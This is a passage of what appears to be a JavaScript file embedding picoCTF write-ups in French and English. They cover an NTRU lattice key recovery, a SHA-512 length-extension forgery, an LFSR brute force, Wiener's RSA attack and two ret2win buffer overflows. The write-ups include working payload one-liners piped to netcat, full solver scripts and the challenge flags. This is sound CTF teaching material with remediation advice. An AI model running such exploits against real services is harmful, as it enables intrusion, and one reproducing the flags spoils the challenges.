De la clé publique:
\\[
h = p f^{-1} g \\pmod q
\\]
On multiplie par \`p^{-1}\` modulo \`q\`:
\\[
h' = p^{-1}h = f^{-1}g \\pmod q
\\]
Donc:
\\[
g \\equiv f h' \\pmod q
\\]

Si \`f,g\` sont ternaires/petits, on peut chercher un **vecteur court** correspondant à cette relation dans un réseau NTRU.

---

## 3. Construction du réseau NTRU

On passe en représentation vecteur de taille \`N\` (coeffs de polynômes).
On construit la matrice circulante \`H\` telle que \`H f = f * h'\` (convolution cyclique).

Base du réseau (dimension \`2N\`):
\\[
B = \\begin{pmatrix}
I_N & H \\\\
0   & qI_N
\\end{pmatrix}
\\]

Pour un vecteur entier \`x\`:
\\[
(x, xH + qy)
\\]
appartient au réseau, et quand \`x=f\`, la seconde partie vaut \`g\` (à un multiple de \`q\` près), donc on obtient un vecteur court proche de \`(f,g)\`.

Ensuite on applique **LLL** pour extraire des vecteurs courts candidats.

---

## 4. Point critique d’implémentation

Le piège principal: la **convention d’indexation** de la matrice circulante.

Pour que la multiplication matricielle corresponde à la convolution cyclique utilisée dans le solveur, il faut:
\\[
H[i,j] = h'[(j-i) \\bmod N]
\\]

Avec l’orientation inverse (\`(i-j)\`), les candidats LLL ne vérifient pas la bonne relation et le déchiffrement échoue.

---

## 5. Procédure d’exploitation

1. Lire \`public.txt\`.
2. Calculer \`h' = p^{-1} h mod q\`.
3. Construire \`H\` circulante.
4. Construire \`B\` puis lancer \`LLL\`.
5. Parcourir les lignes courtes \`(f,g)\` candidates.
6. Vérifier la relation NTRU:
   - \`f * h' == g (mod q)\`
7. Tester le déchiffrement avec \`f\`:
   - calcul de \`a = f*c mod q\`
   - recentrage des coefficients dans \`[-q/2, q/2]\`
   - \`m = f_p^{-1} * a (mod p)\`
   - vérifier que \`m\` contient uniquement 0/1
   - reconstruire ASCII et chercher \`picoCTF{...}\`

---

## 6. Script de solve

Un solveur a été écrit dans:
- \`solve.py\`

Exécution:
\`\`\`bash
HOME=/tmp sage -python solve.py
\`\`\`

Sortie:
\`\`\`text
picoCTF{th4ts_s0_N0t_TRU3_0729b9da}
\`\`\`

---

## 7. Flag

\`\`\`text
picoCTF{th4ts_s0_N0t_TRU3_0729b9da}
\`\`\`

---

## 8. Pourquoi l’attaque marche ici

- \`N\` est petit (\`48\`), donc LLL en dimension \`96\` est très faisable.
- \`f,g,r\` sont ternaires (très courts).
- La structure NTRU crée un vecteur exceptionnellement court dans le réseau public.
- LLL suffit pour faire ressortir ce vecteur (ou une combinaison équivalente signe près).

En pratique, ce challenge illustre le principe classique: **si paramètres et bruit sont faibles, la géométrie du réseau fuit la clé privée**.
`
writeupContents["Related Message"] = ``
writeupContents["SecureDot"] = `# Secure Dot Product

## Challenge summary

We are given:

- The server source in [remote.py](/Users/wizard/Desktop/picot/crypto/securedot/remote.py)
- A remote service that prints:
  - an AES-CBC IV
  - an AES-CBC ciphertext of the flag
  - five "trusted" vectors and their salted SHA-512 hashes

The service then offers a dot-product oracle:

- we send a vector
- we send its salted hash
- if the hash matches, the server returns the dot product of that vector with the 32-byte AES key

At first glance this looks safe because we are only allowed to query "trusted" vectors. The bug is that the trust mechanism is broken.

Recovered flag:

\`\`\`text
picoCTF{n0t_so_s3cure_.x_w1th_sh@512_190c9998}
\`\`\`

---

## Source analysis

The important parts are these:

\`\`\`python
def hash_vector(self, vector):
    vector_encoding = vector[1:-1].encode('latin-1')
    return hashlib.sha512(self.salt + vector_encoding).digest().hex()
\`\`\`

\`\`\`python
def parse_vector(self, vector):
    sanitized = "".join(c if c in '0123456789,[]' else '' for c in vector)
    try:
        parsed = ast.literal_eval(sanitized)
    except (ValueError, SyntaxError, TypeError):
        return None
    if isinstance(parsed, list):
        return parsed
    return None
\`\`\`

\`\`\`python
vector_input = input("Enter your vector: ")
vector_input = vector_input.encode().decode('unicode_escape')
vector = self.parse_vector(vector_input)
vector_hash = self.hash_vector(vector_input)
\`\`\`

There are three distinct problems:

1. The "salted hash" is a secret-prefix MAC: \`SHA512(salt || message)\`.
2. \`SHA512(secret || message)\` is vulnerable to length extension.
3. The string being hashed and the vector being evaluated are not interpreted the same way.

That third point is the key:

- \`hash_vector()\` hashes the raw decoded string, minus the outer \`[\` and \`]\`
- \`parse_vector()\` strips everything except \`0123456789,[]\`

So if we can produce a new string whose hash is valid, \`parse_vector()\` may still interpret it as a very different vector.

---

## Why length extension works here

The server publishes pairs like:

\`\`\`python
([a, b, c, ...], digest)
\`\`\`

where:

\`\`\`python
digest = SHA512(salt || "a, b, c, ...")
\`\`\`

Note carefully:

- the outer brackets are not part of the hashed message
- the secret \`salt\` length is fixed and known: \`SALT_SIZE = 256\`

For Merkle-Damgard hashes like SHA-512, if we know:

- \`SHA512(secret || message)\`
- the length of \`secret || message\`

then we can compute:

- \`SHA512(secret || message || pad || suffix)\`

without knowing \`secret\`.

Here:

- \`secret = salt\`
- \`message = str(vector)[1:-1]\`
- \`len(secret) = 256\`

So every published trusted hash can be extended into a valid hash for:

\`\`\`text
original_inner || glue_padding || suffix
\`\`\`

The solver implements that directly in [solve.py](/Users/wizard/Desktop/picot/crypto/securedot/solve.py) with:

- \`sha512_pad()\`
- \`sha512_compress()\`
- \`sha512_resume()\`

---

## Turning a trusted vector into a forged query

Suppose the server trusts:

\`\`\`text
[221, -102, 49]
\`\`\`

Its hashed inner string is:

\`\`\`text
221, -102, 49
\`\`\`

We do a length extension and append a suffix such as:

\`\`\`text
,0,0,1
\`\`\`

So the full decoded vector string becomes conceptually:

\`\`\`text
[221, -102, 49 || SHA512_glue_padding || ,0,0,1]
\`\`\`

This exact raw string is hashed by the server, so the forged digest is accepted.

But \`parse_vector()\` is very permissive. It deletes everything except digits, commas, and brackets. That means:

- minus signs are removed
- SHA-512 padding bytes are mostly removed
- any decimal digits that survive remain inside the vector string

Most importantly, our appended \`,0,0,1\` survives exactly.

So the parsed vector becomes:

\`\`\`text
[221, 102, 49, ..., 0, 0, 1]
\`\`\`

not the original vector, and not what was intended by the trust model.

This is enough to build chosen suffixes onto a valid trusted query.

---

## The linear algebra observation

The dot product routine is:

\`\`\`python
def dot_product(self, vector):
    return sum(vector_entry * key_entry for vector_entry, key_entry in zip(vector, self.key_vector))
\`\`\`

The key is 32 bytes:

\`\`\`python
self.key_vector = [byte for byte in key]
\`\`\`

Let the AES key bytes be:

\`\`\`text
k0, k1, ..., k31
\`\`\`

If a parsed vector is:

\`\`\`text
v0, v1, ..., vn
\`\`\`

then the server returns:

\`\`\`text
v0*k0 + v1*k1 + ... + vn*kn
\`\`\`

because \`zip()\` truncates at the shorter input.

So each query gives one linear equation in the AES key bytes.

---

## Why the shortest trusted vector matters

The length-extended query starts from one already trusted vector. Let its sanitized length be \`m\`.

The parsed forged vector will preserve that existing prefix and then append our chosen suffix. That means:

- positions \`0..m-1\` are inherited from the base trusted vector
- positions \`m..\` can be controlled via suffix entries like \`0,0,1\`

If the original trusted vector has dot product:

\`\`\`text
base = sum(base_i * k_i) for i in [0, m-1]
\`\`\`

then a forged query with suffix:

\`\`\`text
,0,0,...,0,1
\`\`\`

placed so the \`1\` lands at index \`j >= m\` returns:

\`\`\`text
base + k_j
\`\`\`

because all newly appended coordinates before \`j\` are zero and the last one is one.

Therefore:

\`\`\`text
k_j = forged_dot - base_dot
\`\`\`

So a single short trusted vector lets us recover every key byte after its length.

That is the core exploit.

---

## Full recovery strategy

### Step 1: Query the five printed trusted vectors normally

For each published \`(vector, hash)\` pair, send:

- the exact \`str(vector)\`
- the exact published hash

This gives five real dot products.

In the solver, this is handled by:

- \`parse_banner()\`
- \`query()\`
- the first loop in \`attack_once()\`

### Step 2: Pick the shortest trusted vector

Let its sanitized length be \`m\`.

If \`m\` is small, that is good:

- we only need to solve the first \`m\` key bytes with a system of equations
- every byte from \`m\` to \`31\` can be recovered directly with forgeries

The challenge hint says the instance "might not always be solvable." This is because the random trusted vectors may not give a short enough base vector, or the remaining prefix system may not be uniquely determined.

My solver simply retries fresh instances until it finds a good one.

### Step 3: Use length extension to recover bytes \`k_m\` through \`k_31\`

For each target position \`j\` from \`m\` to \`31\`, forge:

\`\`\`text
,0,0,...,0,1
\`\`\`

with exactly \`j - m\` zeros before the final \`1\`.

Then:

\`\`\`text
forged_dot = base_dot + k_j
\`\`\`

so:

\`\`\`text
k_j = forged_dot - base_dot
\`\`\`

This recovers the tail of the AES key directly.

### Step 4: Solve the remaining prefix bytes with z3

At this point, only:

\`\`\`text
k0, k1, ..., k_{m-1}
\`\`\`

remain unknown.

We already collected five dot products from the printed vectors. For each of those equations, subtract the contribution of the recovered suffix bytes:

\`\`\`text
rhs' = observed_dot - sum(v_i * k_i for i >= m)
\`\`\`

Now each equation only contains the first \`m\` unknown bytes.

The solver constrains each unknown to:

\`\`\`text
0 <= k_i <= 255
\`\`\`

and asks z3 for a unique solution.

This is implemented in \`solve_prefix()\`.

### Step 5: Decrypt the ciphertext

Once all 32 bytes are known, build the AES key and decrypt:

\`\`\`python
AES.new(key, AES.MODE_CBC, iv).decrypt(ciphertext)
\`\`\`

Then unpad and check for:

\`\`\`text
picoCTF{...}
\`\`\`

That final step verifies the recovery.

---

## Important subtlety: negatives disappear

One easy thing to miss is that \`parse_vector()\` strips \`-\`.

So:

\`\`\`text
[-144, 132, 187]
\`\`\`

is actually interpreted as:

\`\`\`text
[144, 132, 187]
\`\`\`

Likewise:

\`\`\`text
[18, -40, 87, -163]
\`\`\`

becomes:

\`\`\`text
[18, 40, 87, 163]
\`\`\`

This matters in two places:

1. When computing the base dot products from the printed vectors.
2. When choosing the shortest vector.

The solver therefore sanitizes each displayed vector before using it mathematically:

\`\`\`python
def sanitize_vector(vector):
    s = str(list(vector))
    return ast.literal_eval("".join(c for c in s if c in "0123456789,[]"))
\`\`\`

---

## Why retries are needed

Each instance generates five random trusted vectors of random lengths from 1 to 32.

The exploit is easiest when the shortest sanitized vector is very short.

If the shortest vector length is:

- small, the prefix system is tiny and likely solvable
- large, too many key bytes remain unknown and five equations may be insufficient

In my solve script I used:

\`\`\`python
if prefix_len > 5:
    io.close()
    return None
\`\`\`

That is not a theoretical limit of the vulnerability. It is just a practical cutoff:

- \`m <= 5\` leaves at most 5 unknown prefix bytes
- we have 5 equations from the five trusted vectors
- uniqueness is much more likely

So the solver reconnects until it gets a favorable instance.

---

## Exploit flow in the script

The final exploit is in [solve.py](/Users/wizard/Desktop/picot/crypto/securedot/solve.py).

High-level flow:

1. Connect to the remote service.
2. Parse IV, ciphertext, and trusted \`(vector, hash)\` pairs.
3. Sanitize the printed vectors the same way the server does.
4. Pick the shortest trusted vector.
5. Query all five trusted vectors normally to get five dot products.
6. Use SHA-512 length extension on the shortest vector's hash.
7. Append \`,0,...,1\` suffixes to recover key bytes one by one.
8. Solve the remaining prefix bytes with z3.
9. Decrypt the AES-CBC ciphertext.
10. If the instance is bad, reconnect and retry.

The actual flag-producing run returned:

\`\`\`text
picoCTF{n0t_so_s3cure_.x_w1th_sh@512_190c9998}
\`\`\`

---

## Minimal mathematical example

Assume the shortest sanitized trusted vector is:

\`\`\`text
[a, b]
\`\`\`

and its dot product is:

\`\`\`text
D = a*k0 + b*k1
\`\`\`

Now forge a valid trusted query that parses as:

\`\`\`text
[a, b, 1]
\`\`\`

Then the server returns:

\`\`\`text
D2 = a*k0 + b*k1 + k2 = D + k2
\`\`\`

So:

\`\`\`text
k2 = D2 - D
\`\`\`

Likewise:

\`\`\`text
[a, b, 0, 1] -> D + k3
[a, b, 0, 0, 1] -> D + k4
\`\`\`

and so on.

This is exactly how the tail of the 32-byte AES key is recovered.

---

## Root cause

This service breaks for multiple independent reasons:

1. It uses raw \`SHA512(secret || message)\` as a MAC.
2. It trusts a hash over one representation of input, but computes on another representation.
3. It decodes escape sequences before validation.
4. It sanitizes by deletion instead of strict parsing.

Any one of these would be risky. Combined, they make the trust model collapse completely.

---

## How to fix it

A correct design would require all of the following:

1. Replace \`SHA512(secret || message)\` with HMAC-SHA-512.
2. Parse the input once into a canonical structure.
3. Hash exactly the canonical serialized structure that will be evaluated.
4. Reject malformed input instead of deleting characters.
5. Do not use \`unicode_escape\` on attacker-controlled input.

In other words:

- canonical parse first
- canonical serialize second
- authenticate that exact byte representation with HMAC

---

## Conclusion

The intended "only trusted vectors are allowed" defense fails because the server authenticates the wrong representation with a length-extension-vulnerable construction.

That lets us turn one trusted vector into many forged trusted vectors. With those forged queries we recover most AES key bytes directly and solve the remaining few with the original dot-product equations, then decrypt the flag.

Final flag:

\`\`\`text
picoCTF{n0t_so_s3cure_.x_w1th_sh@512_190c9998}
\`\`\`



By K1llTh3m
`
writeupContents["ShiftRegister"] = `# Writeup – shift registers (picoCTF) | 200 pts

**Auteur :** Philip Thayer  
**Catégorie :** Cryptographie  
**Flag :** \`picoCTF{l1n3ar_f33dback_sh1ft_r3g}\`

---

## 1. Analyse du challenge

On nous fournit deux fichiers :

- **\`chall.py\`** : le code source du chiffrement
- **\`output.txt\`** : le ciphertext en hexadécimal

\`\`\`
21c1b705764e4bfdafd01e0bfdbc38d5eadf92991cdd347064e37444e517d661cea9
\`\`\`

---

## 2. Comprendre le code

### La clé

\`\`\`python
key = bytes_to_long(get_random_bytes(126))
\`\`\`

La clé est générée aléatoirement : **126 octets** soit **1008 bits**. Elle semble très grande, donc a priori résistante à une attaque brute-force directe.

### L'initialisation du LFSR

\`\`\`python
lfsr = key & 0xFF
\`\`\`

**Faille critique ici !** On ne garde que les **8 bits de poids faible** de la clé. Peu importe la taille de la clé, le registre LFSR initial est compris entre \`0\` et \`255\` — soit seulement **256 valeurs possibles**.

### La fonction \`steplfsr\`

\`\`\`python
def steplfsr(lfsr):
    b7 = (lfsr >> 7) & 1
    b5 = (lfsr >> 5) & 1
    b4 = (lfsr >> 4) & 1
    b3 = (lfsr >> 3) & 1

    feedback = b7 ^ b5 ^ b4 ^ b3
    lfsr = (feedback << 7) | (lfsr >> 1)
    return lfsr
\`\`\`

C'est un **LFSR 8 bits** (Linear Feedback Shift Register) :
- Le nouveau bit de feedback est calculé en XORant les bits aux positions 7, 5, 4, 3
- Le registre est décalé vers la droite d'un bit
- Le bit de feedback est injecté en position 7 (bit de poids fort)

À chaque appel, le LFSR produit 1 octet de keystream (la valeur entière du registre).

### Le chiffrement

\`\`\`python
def encrypt_lfsr(pt_bytes):
    output = bytearray()
    lfsr = key & 0xFF
    for p in pt_bytes:
        lfsr = steplfsr(lfsr)
        ks = lfsr
        output.append(p ^ ks)
    return bytes_to_long(bytes(output))
\`\`\`

Chaque octet du plaintext est XORé avec l'état courant du LFSR après un pas. C'est un **chiffrement par flot** (stream cipher) classique.

---

## 3. Identification de la vulnérabilité

Le problème fondamental est le suivant :

> **La clé de 126 octets est réduite à 8 bits.**

Le LFSR ne peut avoir que **255 états initiaux distincts** (0 est exclu car le registre resterait à 0 pour toujours dans certains LFSR).

De plus, nous connaissons le format du flag picoCTF : **les flags commencent toujours par \`picoCTF{\`**.

Cette connaissance du plaintext (attaque à texte clair connu) combinée à l'espace de clé minuscule rend l'attaque triviale.

---

## 4. Attaque : Bruteforce des 255 états initiaux

### Stratégie

1. Pour chaque valeur possible de \`lfsr_init\` de 1 à 255 :
   - Générer les 8 premiers octets de keystream (autant que la longueur de \`"picoCTF{"\`)
   - XORer les 8 premiers octets du ciphertext avec ce keystream
   - Vérifier si le résultat est égal à \`picoCTF{\`
2. Si c'est le cas, on a trouvé l'état initial → déchiffrer tout le ciphertext

### Code de la solution

\`\`\`python
ct_hex = "21c1b705764e4bfdafd01e0bfdbc38d5eadf92991cdd347064e37444e517d661cea9"
ct_bytes = bytes.fromhex(ct_hex)

def steplfsr(lfsr):
    b7 = (lfsr >> 7) & 1
    b5 = (lfsr >> 5) & 1
    b4 = (lfsr >> 4) & 1
    b3 = (lfsr >> 3) & 1
    feedback = b7 ^ b5 ^ b4 ^ b3
    lfsr = (feedback << 7) | (lfsr >> 1)
    return lfsr

known_prefix = b"picoCTF{"

for init_lfsr in range(1, 256):
    lfsr = init_lfsr
    keystream = []
    for _ in range(len(known_prefix)):
        lfsr = steplfsr(lfsr)
        keystream.append(lfsr)
    
    decrypted = bytes([ct_bytes[i] ^ keystream[i] for i in range(len(known_prefix))])
    
    if decrypted == known_prefix:
        print(f"[+] LFSR initial trouvé : {init_lfsr}")
        # Déchiffrement complet
        lfsr = init_lfsr
        plaintext = []
        for c in ct_bytes:
            lfsr = steplfsr(lfsr)
            plaintext.append(c ^ lfsr)
        print(f"[+] Plaintext : {bytes(plaintext)}")
        break
\`\`\`

### Résultat

\`\`\`
[+] LFSR initial trouvé : 162
[+] Plaintext : b'picoCTF{l1n3ar_f33dback_sh1ft_r3g}'
\`\`\`

---

## 5. Flag

\`\`\`
picoCTF{l1n3ar_f33dback_sh1ft_r3g}
\`\`\`

---

## 6. Leçons retenues

| Vulnérabilité | Explication |
|---|---|
| Réduction de clé | \`key & 0xFF\` ramène 1008 bits à 8 bits |
| Espace de clé faible | Seulement 255 états initiaux possibles |
| LFSR comme stream cipher | Connu pour être cryptographiquement faible seul |
| Known-plaintext attack | Le format du flag est connu → XOR facile |

### Pourquoi les LFSR seuls sont dangereux

Un LFSR est **linéaire** — une fois l'état initial connu, toute la séquence est déterministe et prévisible. De plus :
- L'état interne est petit (ici 8 bits seulement)
- Il n'y a aucun élément non-linéaire qui renforcerait la sécurité
- En cryptographie moderne, on combine plusieurs LFSR ou on les combine avec des fonctions non-linéaires (ex : Grain, Trivium)

### Bonne pratique

Pour un chiffrement sécurisé, il faut :
- Utiliser **toute la clé** (ici les 126 octets)
- Utiliser un algorithme éprouvé (AES-CTR, ChaCha20...)
- Ne jamais tronquer une clé sans raison valable

---

*Writeup rédigé par K1llTh3m*
`
writeupContents["Small Trouble"] = `# Writeup: Small Trouble — picoCTF (200 pts)
**Author:** K1llTh3m  
**Category:** Cryptography  
**Flag:** \`picoCTF{sm4ll_d_3d2584a9}\`

---

## Description

> Everything seems secure; strong numbers, familiar parameters but something small might ruin it all. Can you recover the message?

**Hint:** This might be a job for Boneh-Durfee.

---

## Analyse du code source

On nous fournit \`encryption.py\` :

\`\`\`python
from Crypto.Util.Number import getPrime, inverse, bytes_to_long
import random

p = getPrime(1048)
q = getPrime(1048)
n = p * q
phi = (p - 1) * (q - 1)

d = getPrime(256)       # <-- Problème ici
e = inverse(d, phi)     # e calculé à partir de d

flag = b'picoCTF{...}'
m = bytes_to_long(flag)
c = pow(m, e, n)
\`\`\`

**Erreur critique :** Dans une implémentation RSA standard, on génère d'abord \`e\` (souvent 65537), puis on calcule \`d = e⁻¹ mod φ(n)\`. Ici, le code fait l'inverse : il génère \`d\` comme un petit nombre aléatoire (256 bits) et calcule \`e\` à partir de \`d\`. Cela rend \`d\` très petit par rapport à \`n\` (~2096 bits), ce qui rend RSA vulnérable.

---

## La Vulnérabilité : Petit exposant privé (Small Private Exponent)

### Contexte mathématique

Dans RSA :
- \`n = p × q\` (ici ~2096 bits)
- \`e × d ≡ 1 (mod φ(n))\`
- \`d\` est **privé** et doit être grand

Ici, \`d\` est un premier de **256 bits** seulement, alors que \`n\` fait 2096 bits.

Le **théorème de Wiener (1990)** stipule que si :

\`\`\`
d < (1/3) × n^(1/4)
\`\`\`

Alors on peut retrouver \`d\` efficacement en calculant le **développement en fractions continues** de \`e/n\`.

Dans notre cas :
- \`n^(1/4)\` est ~524 bits
- \`d\` est 256 bits → bien en dessous du seuil → **attaque de Wiener applicable**

### Pourquoi ça marche ?

Puisque \`e × d = 1 + k × φ(n)\`, on a :

\`\`\`
e/n ≈ k/d
\`\`\`

Donc \`k/d\` est une approximation très proche de \`e/n\`. Le théorème des fractions continues garantit que \`k/d\` apparaîtra comme l'une des convergentes du développement en fractions continues de \`e/n\`.

---

## Exploitation : Attaque de Wiener

### Algorithme

1. Calculer les coefficients du développement en fractions continues de \`e/n\`
2. Pour chaque convergente \`k/d\` :
   - Calculer \`φ(n) = (e×d - 1) / k\`
   - Vérifier si \`b = n - φ(n) + 1\` donne un discriminant \`b² - 4n\` parfaitement carré
   - Si oui : \`p = (b + √disc) / 2\`, \`q = (b - √disc) / 2\`
   - Vérifier \`p × q == n\`
3. Déchiffrer avec \`m = c^d mod n\`

### Script Python

\`\`\`python
from math import isqrt

n = 3980993015101017140353277...  # valeur du challenge
e = 3336497038614663222541921...
c = 1826031079095822845536526...

def continued_fraction(a, b):
    while b:
        yield a // b
        a, b = b, a % b

def convergents(cf_list):
    h0, h1 = 0, 1
    k0, k1 = 1, 0
    for a in cf_list:
        h0, h1 = h1, a*h1 + h0
        k0, k1 = k1, a*k1 + k0
        yield h1, k1

def wiener_attack(e, n):
    for k, d in convergents(continued_fraction(e, n)):
        if k == 0:
            continue
        if (e*d - 1) % k != 0:
            continue
        phi = (e*d - 1) // k
        b = n - phi + 1
        disc = b*b - 4*n
        if disc < 0:
            continue
        sq = isqrt(disc)
        for s in [sq-1, sq, sq+1]:
            if s >= 0 and s*s == disc:
                p = (b + s) // 2
                q = (b - s) // 2
                if p*q == n:
                    return d, p, q
    return None

result = wiener_attack(e, n)
d, p, q = result
m = pow(c, d, n)
flag = m.to_bytes((m.bit_length() + 7) // 8, 'big')
print(flag)  # b'picoCTF{sm4ll_d_3d2584a9}'
\`\`\`

### Résultat

\`\`\`
d = 70665447137626744270376541365651056764139589257356990807994269489091258603567
Flag: picoCTF{sm4ll_d_3d2584a9}
\`\`\`

---

## Pourquoi l'Hint mentionne Boneh-Durfee ?

L'attaque de **Boneh-Durfee (1999)** est une généralisation plus puissante qui fonctionne jusqu'à \`d < n^0.292\`. Elle utilise la réduction de réseau (**algorithme LLL**) sur un réseau de dimension supérieure.

Dans ce challenge, le ratio \`d/n = 256/2096 ≈ 0.122\` est tellement petit que l'attaque de Wiener (plus simple, seuil \`d < n^0.25\`) suffit amplement. Boneh-Durfee n'était pas nécessaire ici.

| Attaque | Condition | Méthode |
|---------|-----------|---------|
| Wiener | \`d < n^0.25\` | Fractions continues |
| Boneh-Durfee | \`d < n^0.292\` | Réseau LLL |

---

## Correction de la Vulnérabilité

\`\`\`python
# ✅ CORRECT
e = 65537
d = inverse(e, phi)

# ❌ VULNÉRABLE (comme dans le challenge)
d = getPrime(256)
e = inverse(d, phi)
\`\`\`

La règle d'or : **ne jamais choisir \`d\` petit**. L'exposant public \`e\` peut être petit (65537 est standard), mais le privé \`d\` doit être aussi grand que \`n\`.

---

## Conclusion

Le nom du challenge "**Small Trouble**" est un jeu de mots : le "petit" (\`small\`) problème vient d'un \`d\` trop petit. En renversant la génération des clés RSA, le challenge crée une vulnérabilité classique exploitable en quelques secondes avec l'attaque de Wiener.

**Flag : \`picoCTF{sm4ll_d_3d2584a9}\`**
`
writeupContents["Echoescape1"] = `# Echo Escape 1 - Writeup détaillé

## Informations du challenge
- **Nom**: Echo Escape 1
- **Catégorie**: Binary Exploitation
- **Points**: 100
- **Auteur**: Yahaya Meddy
- **Service distant**: \`nc mysterious-sea.picoctf.net 65417\`

## Énoncé (résumé)
Le binaire propose un service d'echo "sécurisé". L'objectif est de forcer le programme à afficher le flag caché.

Indices donnés:
- Buffer de taille 32 mais lecture de 128 octets.
- Possibilité de rediriger le flux d'exécution.

## Analyse du code source
Le code clé:

\`\`\`c
void win() {
    FILE *fp = fopen("flag.txt", "rb");
    ...
    fread(buffer, 1, sizeof(buffer), fp);
    fwrite(buffer, 1, n, stdout);
}

int main() {
    char buf[32];
    ...
    read(0, buf, 128);
    printf("Hello, %s\\n", buf);
    ...
}
\`\`\`

### Vulnérabilité
- \`buf\` fait **32 octets**.
- \`read(0, buf, 128)\` autorise **jusqu'à 128 octets**.
- Cela provoque un **buffer overflow sur la stack**.

## Objectif d'exploitation
Le binaire contient déjà une fonction \`win()\` qui lit et affiche \`flag.txt\`.
L'idée est donc un **ret2win**:
1. Déborder \`buf\`.
2. Écraser l'adresse de retour de \`main\`.
3. Remplacer cette adresse par l'adresse de \`win()\`.

## Vérifications utiles
### Protections
Le binaire est non-PIE, sans canary:
- \`No canary found\`
- \`PIE: No PIE (0x400000)\`
- \`NX: enabled\` (ce qui n'empêche pas ret2win)

### Adresse de \`win\`
Avec \`nm\`:
\`\`\`bash
nm -n 'vuln (1)' | rg ' win| main'
\`\`\`
On obtient:
- \`win = 0x401256\`

## Calcul de l'offset jusqu'à RIP
Stack frame de \`main\`:
- \`buf[32]\`
- \`saved rbp\` (8 octets)
- puis \`RIP\`

Donc offset à \`RIP\`:
- \`32 + 8 = 40\` octets.

## Construction du payload
Payload final:
- \`"A" * 40\`
- puis l'adresse \`win\` en little-endian 64-bit

En Python:
\`\`\`python
b"A"*40 + (0x401256).to_bytes(8, "little") + b"\\n"
\`\`\`

## Exploitation distante
Commande utilisée:

\`\`\`bash
python3 -c 'import sys;sys.stdout.buffer.write(b"A"*40 + (0x401256).to_bytes(8,"little") + b"\\n")' | nc mysterious-sea.picoctf.net 65417
\`\`\`

## Sortie obtenue
Le service retourne:

\`\`\`text
Welcome to the secure echo service!
Please enter your name: Hello, AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAV\\x12@
Thank you for using our service.
picoCTF{3ch0_s3rv1c3_br34k5_5f4859dd}
\`\`\`

## Flag

\`\`\`text
picoCTF{3ch0_s3rv1c3_br34k5_5f4859dd}
\`\`\`

## Pourquoi ça marche
- Le programme lit trop de données dans un buffer trop petit.
- On contrôle l'adresse de retour de \`main\`.
- On redirige vers \`win()\` au lieu de retourner normalement.
- \`win()\` affiche directement le contenu de \`flag.txt\`.

## Remédiation (côté défense)
- Remplacer \`read(0, buf, 128)\` par \`read(0, buf, sizeof(buf)-1)\`.
- Forcer la terminaison NUL avant \`%s\`.
- Compiler avec protections renforcées:
  - \`-fstack-protector-strong\`
  - \`-D_FORTIFY_SOURCE=2\`
  - \`-Wl,-z,relro,-z,now\`
  - \`-fPIE -pie\`
`
writeupContents["Echoescape2"] = `# Echo Escape 2 - Writeup detaille

Challenge: \`Echo Escape 2\`  
Categorie: \`Binary Exploitation\`  
Points: \`100\`  
Auteur: \`Yahaya Meddy\`

## Enonce
Le binaire utilise \`fgets()\` au lieu de \`gets()\`, mais avec une mauvaise taille.  
Objectif: exploiter ce bug pour appeler la fonction cachee qui lit \`flag.txt\`.

Connexion distante:

\`\`\`bash
nc dolphin-cove.picoctf.net 59425
\`\`\`

## 1) Fichiers fournis

Le challenge contient:

- \`vuln\` (binaire ELF 32-bit)
- \`vuln.c\` (code source)

## 2) Analyse du code source

Code critique dans \`vuln.c\`:

\`\`\`c
void vuln() {
    char buf[32];
    printf("Enter the secret key: ");
    fflush(stdout);

    fgets(buf, 128, stdin);   // <- Bug ici
    printf("You entered:, %s\\n", buf);
}
\`\`\`

La fonction \`win()\`:

\`\`\`c
void win() {
    FILE *fp = fopen("flag.txt", "r");
    ...
    fgets(flag, sizeof(flag), fp);
    printf("Flag: %s\\n", flag);
}
\`\`\`

Vulnerabilite:

- \`buf\` fait \`32\` octets.
- \`fgets(buf, 128, stdin)\` autorise jusqu'a \`127\` caracteres + \`\\0\`.
- On peut donc ecraser la pile au-dela de \`buf\`, jusqu'a l'adresse de retour.

Conclusion: vulnerability de type **stack buffer overflow**, exploitable en **ret2win**.

## 3) Informations binaires utiles

Verification des protections:

- Architecture: \`i386\` (32-bit)
- \`No PIE\` -> adresses fixes (important pour ret2win)
- \`NX enabled\` -> pas besoin de shellcode ici, on reutilise \`win()\`
- \`No canary\` -> pas de protection anti-overflow sur pile

Adresse de \`win()\`:

\`\`\`bash
nm -n vuln | grep ' win$'
\`\`\`

Resultat:

\`\`\`text
08049276 T win
\`\`\`

Donc \`win = 0x08049276\`.

## 4) Calcul de l'offset jusqu'a EIP

Disassembly de \`vuln\` montre:

- buffer a \`[ebp-0x28]\`
- adresse de retour a \`[ebp+0x4]\`

Distance:

- de \`ebp-0x28\` a \`ebp\` -> \`0x28 = 40\` octets
- puis \`+4\` pour atteindre l'adresse de retour
- offset total = \`44\` octets

Donc il faut:

- \`44\` octets de remplissage
- puis 4 octets little-endian de \`win()\`

## 5) Payload

Structure du payload:

\`\`\`text
"A"*44 + p32(0x08049276) + "\\n"
\`\`\`

Generation/envoi direct:

\`\`\`bash
python3 -c 'import sys; sys.stdout.buffer.write(b"A"*44 + (0x08049276).to_bytes(4,"little") + b"\\n")' | nc dolphin-cove.picoctf.net 59425
\`\`\`

## 6) Resultat

Sortie obtenue:

\`\`\`text
Enter the secret key: You entered:, AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAv�

Flag: picoCTF{fgets_0v3rfl0w42_35bacedf}
\`\`\`

Flag:

\`\`\`text
picoCTF{fgets_0v3rfl0w42_35bacedf}
\`\`\`

## 7) Pourquoi ca marche

- \`fgets()\` est plus sur que \`gets()\`, **mais seulement si la taille fournie correspond au vrai buffer**.
- Ici, le developpeur a passe \`128\` au lieu de \`sizeof(buf)\` (\`32\`), ce qui reintroduit un overflow.
- En ecrasant l'adresse de retour, on redirige le flux vers \`win()\`, qui affiche le flag.

## 8) Correctif (defense)

Corrections minimales:

1. Utiliser la bonne taille:

\`\`\`c
fgets(buf, sizeof(buf), stdin);
\`\`\`

2. Compiler avec protections fortes:

\`\`\`bash
-fstack-protector-strong -D_FORTIFY_SOURCE=2 -Wl,-z,relro,-z,now -fPIE -pie
\`\`\`

3. Valider les entrees et limiter les primitives dangereuses de controle de flux.

---

Writeup redige apres exploitation reussie de l'instance distante.
`
writeupContents["Heap Havoc"] = `# picoCTF - Heap Havoc (200 pts)

Auteur du challenge: Yahaya Meddy  
Type: \`pwn\` / \`heap overflow\` + \`GOT overwrite\`  
Binaire: \`vuln\` (ELF 32-bit, non stripped)  

## 1. Énoncé résumé

